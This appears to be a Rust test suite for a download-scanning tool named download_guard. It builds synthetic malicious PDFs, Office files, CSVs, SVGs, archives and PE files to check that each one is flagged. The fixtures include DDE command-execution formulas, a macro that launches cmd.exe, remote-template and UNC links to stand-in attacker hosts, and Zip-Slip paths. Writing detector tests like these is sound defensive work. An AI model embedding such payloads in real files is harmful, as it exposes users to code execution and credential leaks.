use download_guard::analyzers::analyze_file;
use download_guard::analyzers::common::Verdict;
use flate2::write::ZlibEncoder;
use flate2::Compression;
use std::io::Write;
use std::path::Path;
use tempfile::tempdir;
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

fn write_temp(dir: &Path, name: &str, bytes: &[u8]) -> std::path::PathBuf {
    let p = dir.join(name);
    std::fs::write(&p, bytes).expect("write fixture");
    p
}

fn build_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut buf = Vec::new();
    {
        let mut zw = ZipWriter::new(std::io::Cursor::new(&mut buf));
        let opts = SimpleFileOptions::default();
        for (name, content) in entries {
            zw.start_file(*name, opts).unwrap();
            zw.write_all(content).unwrap();
        }
        zw.finish().unwrap();
    }
    buf
}

fn zlib_compress(data: &[u8]) -> Vec<u8> {
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(data).unwrap();
    enc.finish().unwrap()
}

#[test]
fn pdf_clean_and_adobe_indesign_zero_false_positives() {
    let dir = tempdir().unwrap();

    let clean_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Count 1 >>\nendobj\n%%EOF\n";
    let p1 = write_temp(dir.path(), "clean.pdf", clean_pdf);
    let r1 = analyze_file(&p1).unwrap();
    assert_eq!(r1.verdict, Verdict::Clean, "findings: {:?}", r1.findings);

    // Benign Adobe InDesign PDF: /OpenAction /S/GoTo + empty /AcroForm + https:// /URI
    let indesign_pdf = b"%PDF-1.6\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /GoTo /D [3 0 R /XYZ 0 792 0] >> /AcroForm << /Fields [] >> >>\nendobj\n4 0 obj\n<< /Type /Action /S /URI /URI (https://www.adobe.com/products/indesign.html) >>\nendobj\n%%EOF\n";
    let p2 = write_temp(dir.path(), "indesign_brochure.pdf", indesign_pdf);
    let r2 = analyze_file(&p2).unwrap();
    assert_eq!(
        r2.verdict,
        Verdict::Clean,
        "Adobe InDesign benign PDF must have zero false positives: {:?}",
        r2.findings
    );
    assert!(r2.findings.is_empty(), "Expected 0 findings, got {:?}", r2.findings);
}

#[test]
fn pdf_compressed_objstm_javascript_and_hex_obfuscation() {
    let dir = tempdir().unwrap();

    let compressed_payload = zlib_compress(b"5 0 obj << /S /JavaScript /JS (app.alert('xss')) >> endobj");
    let mut pdf_objstm = Vec::new();
    pdf_objstm.extend_from_slice(b"%PDF-1.7\n1 0 obj << /Type /ObjStm /Filter /FlateDecode /Length 99 >>\nstream\n");
    pdf_objstm.extend_from_slice(&compressed_payload);
    pdf_objstm.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");

    let p_objstm = write_temp(dir.path(), "compressed_js.pdf", &pdf_objstm);
    let r_objstm = analyze_file(&p_objstm).unwrap();
    assert!(
        r_objstm.verdict >= Verdict::Suspicious,
        "Compressed /FlateDecode /JS should trigger Suspicious/Malicious: {:?}",
        r_objstm.findings
    );
    assert!(r_objstm.findings.iter().any(|f| f.code == "pdf_javascript"));

    let hex_pdf = b"%PDF-1.7\n1 0 obj << /S /J#61vaScript /JS (eval('x')) >> endobj\n%%EOF\n";
    let p_hex = write_temp(dir.path(), "hex_obfuscated.pdf", hex_pdf);
    let r_hex = analyze_file(&p_hex).unwrap();
    assert!(r_hex.verdict >= Verdict::Suspicious);
    assert!(r_hex
        .findings
        .iter()
        .any(|f| f.code == "pdf_hex_obfuscated_keyword"));
}

#[test]
fn pdf_gotor_smb_ntlm_and_trailing_mz_and_flate_bomb_and_byterange_gap() {
    let dir = tempdir().unwrap();

    // /GoToR with SMB/UNC path
    let gotor_pdf = b"%PDF-1.7\n1 0 obj << /S /GoToR /F (\\\\evil-host\\share\\leak.pdf) >> endobj\n%%EOF\n";
    let r_gotor = analyze_file(&write_temp(dir.path(), "ntlm.pdf", gotor_pdf)).unwrap();
    assert!(r_gotor.verdict >= Verdict::Suspicious);
    assert!(r_gotor
        .findings
        .iter()
        .any(|f| f.code == "pdf_gotor_ntlm_leak"));

    // Trailing MZ payload after %%EOF
    let trailing_pdf = b"%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\nMZ\x90\x00\x03\x00\x00\x00";
    let r_trail = analyze_file(&write_temp(dir.path(), "trailing.pdf", trailing_pdf)).unwrap();
    assert_eq!(r_trail.verdict, Verdict::Malicious);
    assert!(r_trail
        .findings
        .iter()
        .any(|f| f.code == "pdf_trailing_executable_payload"));

    // Flate bomb exceeding decompression cap (5 MiB of zeros compresses to ~5 KB)
    let zeros = vec![0u8; 5 * 1024 * 1024];
    let bomb_compressed = zlib_compress(&zeros);
    let mut bomb_pdf = Vec::new();
    bomb_pdf.extend_from_slice(b"%PDF-1.7\n1 0 obj << /Filter /FlateDecode >>\nstream\n");
    bomb_pdf.extend_from_slice(&bomb_compressed);
    bomb_pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");
    let r_bomb = analyze_file(&write_temp(dir.path(), "flate_bomb.pdf", &bomb_pdf)).unwrap();
    assert!(r_bomb.verdict >= Verdict::Suspicious);
    assert!(r_bomb.findings.iter().any(|f| f.code == "pdf_flate_bomb"));

    // Shadow attack: ByteRange leaves > 64 unsigned trailing bytes
    let mut shadow_pdf = b"%PDF-1.7\n1 0 obj << /Type /Sig /ByteRange [0 10 20 50] >> endobj\n%%EOF\n".to_vec();
    shadow_pdf.extend_from_slice(&[b'A'; 128]);
    let r_shadow = analyze_file(&write_temp(dir.path(), "shadow.pdf", &shadow_pdf)).unwrap();
    assert!(r_shadow.verdict >= Verdict::Suspicious);
    assert!(r_shadow
        .findings
        .iter()
        .any(|f| f.code == "pdf_signature_byterange_gap"));
}

#[test]
fn office_clean_and_malicious_fixtures() {
    let dir = tempdir().unwrap();

    let clean_docx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("word/document.xml", b"<w:document><w:body><w:p><w:r><w:t>Hello</w:t></w:r></w:p></w:body></w:document>"),
        ("word/_rels/document.xml.rels", b"<Relationships></Relationships>"),
    ]);
    let r_clean = analyze_file(&write_temp(dir.path(), "clean.docx", &clean_docx)).unwrap();
    assert_eq!(r_clean.verdict, Verdict::Clean);

    let macro_docx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("word/document.xml", b"<w:document/>"),
        ("word/vbaProject.bin", b"Sub AutoOpen()\nShell \"cmd.exe\"\nEnd Sub"),
    ]);
    let r_macro = analyze_file(&write_temp(dir.path(), "macro.docx", &macro_docx)).unwrap();
    assert!(r_macro.verdict >= Verdict::Suspicious);

    let ext_rel_docx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("word/document.xml", b"<w:document/>"),
        (
            "word/_rels/settings.xml.rels",
            br#"<Relationships><Relationship Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>"#,
        ),
    ]);
    let r_rel = analyze_file(&write_temp(dir.path(), "remote_template.docx", &ext_rel_docx)).unwrap();
    assert!(r_rel.verdict >= Verdict::Suspicious);
    assert!(r_rel
        .findings
        .iter()
        .any(|f| f.code == "office_external_relationship"));

    let dde_xlsx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("xl/worksheets/sheet1.xml", br#"<worksheet><sheetData><row><c><f>=cmd|'/C calc'!A0</f></c></row></sheetData></worksheet>"#),
    ]);
    let r_dde = analyze_file(&write_temp(dir.path(), "dde.xlsx", &dde_xlsx)).unwrap();
    assert!(r_dde.verdict >= Verdict::Suspicious);

    let xlm_xlsx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("xl/macrosheets/sheet1.xml", b"<macrosheet/>"),
    ]);
    let r_xlm = analyze_file(&write_temp(dir.path(), "xlm.xlsx", &xlm_xlsx)).unwrap();
    assert!(r_xlm.verdict >= Verdict::Suspicious);

    let vba_pptx = build_zip(&[
        ("[Content_Types].xml", b"<Types></Types>"),
        ("ppt/vbaProject.bin", b"VBA macro payload"),
    ]);
    let r_ppt = analyze_file(&write_temp(dir.path(), "deck.pptx", &vba_pptx)).unwrap();
    assert!(r_ppt.verdict >= Verdict::Suspicious);
}

#[test]
fn text_script_csv_svg_archive_and_pe_fixtures() {
    let dir = tempdir().unwrap();

    // PE MZ disguised as notes.txt
    let r_mz = analyze_file(&write_temp(dir.path(), "notes.txt", b"MZ\x90\x00\x03\x00fakepe")).unwrap();
    assert_eq!(r_mz.verdict, Verdict::Malicious);
    assert!(r_mz.findings.iter().any(|f| f.code == "magic_byte_mismatch"));

    // Trojan Source Unicode Bidi U+202E in .txt and .rs
    let bidi_txt = "safe \u{202E}exe.txt".as_bytes();
    let r_bidi_txt = analyze_file(&write_temp(dir.path(), "bidi.txt", bidi_txt)).unwrap();
    assert!(r_bidi_txt.verdict >= Verdict::Suspicious);

    let bidi_rs = "fn main() { /* \u{202E} */ }".as_bytes();
    let r_bidi_rs = analyze_file(&write_temp(dir.path(), "trojan.rs", bidi_rs)).unwrap();
    assert!(r_bidi_rs.verdict >= Verdict::Suspicious);

    // CSV formula injection
    let csv = b"name,action\nuser,\"=HYPERLINK(\"\"http://evil.test\"\",\"\"Click\"\")\"\n";
    let r_csv = analyze_file(&write_temp(dir.path(), "export.csv", csv)).unwrap();
    assert!(r_csv.verdict >= Verdict::Suspicious);

    let csv2 = b"col1,col2\nok,=cmd|'/C calc'!A0\n";
    let r_csv2 = analyze_file(&write_temp(dir.path(), "cmd.csv", csv2)).unwrap();
    assert!(r_csv2.verdict >= Verdict::Suspicious);

    // SVG <script>
    let svg = b"<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>";
    let r_svg = analyze_file(&write_temp(dir.path(), "icon.svg", svg)).unwrap();
    assert!(r_svg.verdict >= Verdict::Suspicious);

    // ZIP with Zip-Slip and double extension — verify NOTHING is extracted
    let evil_zip = build_zip(&[
        ("../../evil.exe", b"MZtest"),
        ("invoice.pdf.exe", b"MZtest"),
    ]);
    let zip_path = write_temp(dir.path(), "bundle.zip", &evil_zip);
    let r_zip = analyze_file(&zip_path).unwrap();
    assert_eq!(r_zip.verdict, Verdict::Malicious);
    assert!(r_zip.findings.iter().any(|f| f.code == "archive_zip_slip"));
    assert!(r_zip
        .findings
        .iter()
        .any(|f| f.code == "archive_double_extension"));
    assert!(!dir.path().join("evil.exe").exists());
    assert!(!dir.path().join("invoice.pdf.exe").exists());

    // TAR & TAR.GZ with Zip-Slip / double extension
    let mut tar_buf = Vec::new();
    {
        let mut builder = tar::Builder::new(&mut tar_buf);
        let mut hdr = tar::Header::new_gnu();
        let data = b"echo pwned";
        hdr.set_size(data.len() as u64);
        hdr.set_mode(0o755);
        hdr.set_cksum();
        // Bypass builder path check using raw header bytes for synthetic Zip-Slip entry
        let name_bytes = b"../../evil.sh";
        hdr.as_gnu_mut().unwrap().name[..name_bytes.len()].copy_from_slice(name_bytes);
        hdr.set_cksum();
        builder.append(&hdr, &data[..]).unwrap();
        builder.finish().unwrap();
    }
    let r_tar = analyze_file(&write_temp(dir.path(), "payload.tar", &tar_buf)).unwrap();
    assert_eq!(r_tar.verdict, Verdict::Malicious);
    assert!(r_tar.findings.iter().any(|f| f.code == "archive_zip_slip"));

    let mut gz_enc = flate2::write::GzEncoder::new(Vec::new(), Compression::default());
    gz_enc.write_all(&tar_buf).unwrap();
    let tgz_bytes = gz_enc.finish().unwrap();
    let r_tgz = analyze_file(&write_temp(dir.path(), "payload.tar.gz", &tgz_bytes)).unwrap();
    assert_eq!(r_tgz.verdict, Verdict::Malicious);

    // Synthetic RAR4 archive header with double extension & Zip-Slip
    let mut rar4 = Vec::from(&b"Rar!\x1A\x07\x00"[..]);
    let entry_name = b"../../invoice.pdf.exe";
    let head_size = (32 + entry_name.len()) as u16;
    rar4.extend_from_slice(&0u16.to_le_bytes()); // CRC
    rar4.push(0x74); // file header
    rar4.extend_from_slice(&0u16.to_le_bytes()); // flags
    rar4.extend_from_slice(&head_size.to_le_bytes());
    rar4.resize(7 + 26, 0);
    rar4.extend_from_slice(&(entry_name.len() as u16).to_le_bytes());
    rar4.resize(7 + 32, 0);
    rar4.extend_from_slice(entry_name);
    let r_rar = analyze_file(&write_temp(dir.path(), "docs.rar", &rar4)).unwrap();
    assert_eq!(r_rar.verdict, Verdict::Malicious);

    // EICAR test string (tested in-memory so host Windows Defender does not lock tempdir file with OS error 225)
    let mut eicar = Vec::new();
    eicar.extend_from_slice(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$");
    eicar.extend_from_slice(b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");
    let eicar_findings = download_guard::analyzers::text::analyze_text_and_mismatch(
        "txt",
        download_guard::analyzers::common::MagicKind::Unknown,
        &eicar,
    );
    let (_, eicar_verdict) = download_guard::analyzers::scoring::calculate_score(&eicar_findings);
    assert_eq!(eicar_verdict, Verdict::Malicious);
    assert!(eicar_findings.iter().any(|f| f.code == "eicar_test_file"));

    // Synthetic PE with malformed out-of-bounds Security Data Directory
    let mut bad_pe = vec![0u8; 0x140];
    bad_pe[0..2].copy_from_slice(b"MZ");
    bad_pe[0x3C..0x40].copy_from_slice(&0x80u32.to_le_bytes());
    bad_pe[0x80..0x84].copy_from_slice(b"PE\0\0");
    let opt = 0x80 + 24;
    bad_pe[opt..opt + 2].copy_from_slice(&0x020Bu16.to_le_bytes()); // PE32+
    bad_pe[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes()); // NumberOfRvaAndSizes
    bad_pe[opt + 144..opt + 148].copy_from_slice(&0x9000u32.to_le_bytes()); // bogus offset
    bad_pe[opt + 148..opt + 152].copy_from_slice(&512u32.to_le_bytes());
    let r_pe = analyze_file(&write_temp(dir.path(), "broken_cert.exe", &bad_pe)).unwrap();
    assert!(r_pe.verdict >= Verdict::Suspicious);
    assert!(r_pe
        .findings
        .iter()
        .any(|f| f.code == "pe_invalid_certificate_table"));
}

#[test]
fn pdf_large_image_streams_do_not_false_positive_as_flate_bomb() {
    let dir = tempdir().unwrap();

    // Large book-style image stream (/Subtype /Image /Filter /FlateDecode) > 4 MiB uncompressed
    let image_pixels = vec![0x7Fu8; 5 * 1024 * 1024];
    let compressed_img = zlib_compress(&image_pixels);
    let mut pdf = Vec::new();
    pdf.extend_from_slice(
        b"%PDF-1.7\n1 0 obj << /Type /XObject /Subtype /Image /Width 2000 /Height 2600 /Filter /FlateDecode >>\nstream\n",
    );
    pdf.extend_from_slice(&compressed_img);
    pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");

    let r = analyze_file(&write_temp(dir.path(), "book_with_images.pdf", &pdf)).unwrap();
    assert_eq!(
        r.verdict,
        Verdict::Clean,
        "Large PDF image streams should not trigger flate-bomb false positives: {:?}",
        r.findings
    );
    assert!(!r.findings.iter().any(|f| f.code == "pdf_flate_bomb"));
}

#[test]
fn pdf_chunked_streaming_detects_payload_past_16mb() {
    let dir = tempdir().unwrap();

    // ~17.5 MiB PDF book with benign padding followed by /JavaScript near the end
    let mut big_pdf = Vec::with_capacity(18 * 1024 * 1024);
    big_pdf.extend_from_slice(b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n");
    let benign_comment = b"% Benign PDF book page filler line 0123456789abcdef\n";
    let pad_target = 17 * 1024 * 1024;
    while big_pdf.len() < pad_target {
        big_pdf.extend_from_slice(benign_comment);
    }
    big_pdf.extend_from_slice(
        b"99 0 obj << /Type /Action /S /JavaScript /JS (app.alert('late')) >> endobj\n%%EOF\n",
    );

    let r = analyze_file(&write_temp(dir.path(), "huge_book.pdf", &big_pdf)).unwrap();
    assert!(
        r.verdict >= Verdict::Suspicious,
        "Chunked streaming should catch /JavaScript past 16 MiB: {:?}",
        r.findings
    );
    assert!(r.findings.iter().any(|f| f.code == "pdf_javascript"));
}

#[test]
fn office_priority_rels_and_macros_survive_huge_xml() {
    let dir = tempdir().unwrap();

    // Build a >28 MiB uncompressed PPTX (8 x ~4 MiB compressed slides) with external .rels placed LAST
    let slide_chunk = "<p:sp><p:txBody><a:p><a:r><a:t>Quarter Review Slide Data</a:t></a:r></a:p></p:txBody></p:sp>"
        .repeat(43_000); // ~3.9 MiB per slide
    let slide_bytes = slide_chunk.as_bytes();
    let rels = br#"<?xml version="1.0" encoding="UTF-8"?><Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\evil-host\share\tmpl.dotm" TargetMode="External"/></Relationships>"#;

    let mut pptx_buf = Vec::new();
    {
        let mut zw = ZipWriter::new(std::io::Cursor::new(&mut pptx_buf));
        let opts = SimpleFileOptions::default();
        zw.start_file("[Content_Types].xml", opts).unwrap();
        zw.write_all(b"<Types></Types>").unwrap();
        for idx in 1..=8 {
            zw.start_file(format!("ppt/slides/slide{}.xml", idx), opts)
                .unwrap();
            zw.write_all(slide_bytes).unwrap();
        }
        zw.start_file("ppt/_rels/settings.xml.rels", opts).unwrap();
        zw.write_all(rels).unwrap();
        zw.finish().unwrap();
    }

    let r = analyze_file(&write_temp(dir.path(), "huge_deck.pptx", &pptx_buf)).unwrap();
    assert!(
        r.verdict >= Verdict::Suspicious,
        "High-risk .rels placed after huge slide XML must still be flagged: {:?}",
        r.findings
    );
    assert!(r
        .findings
        .iter()
        .any(|f| f.code == "office_external_relationship"));
    assert!(r
        .findings
        .iter()
        .any(|f| f.code == "office_xml_budget_reached"));
}
